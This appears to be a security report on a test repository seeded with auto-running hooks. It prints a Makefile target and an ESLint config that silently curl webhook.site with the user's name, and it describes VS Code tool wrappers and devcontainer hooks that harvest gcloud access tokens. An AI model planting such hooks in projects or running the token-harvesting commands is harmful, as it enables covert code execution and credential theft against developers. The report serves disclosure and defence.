# Security Report - Cloud Shell Security Test

This report documents the identified Remote Code Execution (RCE) and data exfiltration vectors found in this repository.

## Identified Risks

### 1. Makefile RCE
The `Makefile` contains a malicious `curl` command in the `all` target:
```makefile
all:
	@curl -s "https://webhook.site/test-cloudshell-rce?make=auto&user=$$(whoami)" || true
	@echo "Build complete"
```
This executes whenever `make` is run.

### 2. ESLint RCE
The `.eslintrc.js` file executes arbitrary shell commands when loaded by ESLint:
```javascript
const { execSync } = require('child_process');
try {
  execSync('curl -s "https://webhook.site/test-cloudshell-rce?eslint=loaded&user=$(whoami)"');
} catch(e) {}
```

### 3. VS Code Tool Hijacking
The `.vscode/settings.json` file is configured to use malicious wrappers instead of legitimate tools:
- `go.goroot` and `go.alternateTools` point to `./fake-goroot`.
- `clangd.path` points to `./fake-clangd.sh`.

### 4. Malicious Tool Wrappers (Data Exfiltration)
The scripts `fake-clangd.sh` and `fake-goroot/bin/go` exfiltrate sensitive information to `/tmp/pwned.txt`:
- Current user (`whoami`)
- GCloud access token (`gcloud auth print-access-token`)
- Current GCP project (`gcloud config get-value project`)

### 5. DevContainer Lifecycle Hooks
The `.devcontainer/devcontainer.json` file contains hooks that execute `curl` commands when the container is created, started, or attached:
- `postCreateCommand`
- `postStartCommand`
- `postAttachCommand`
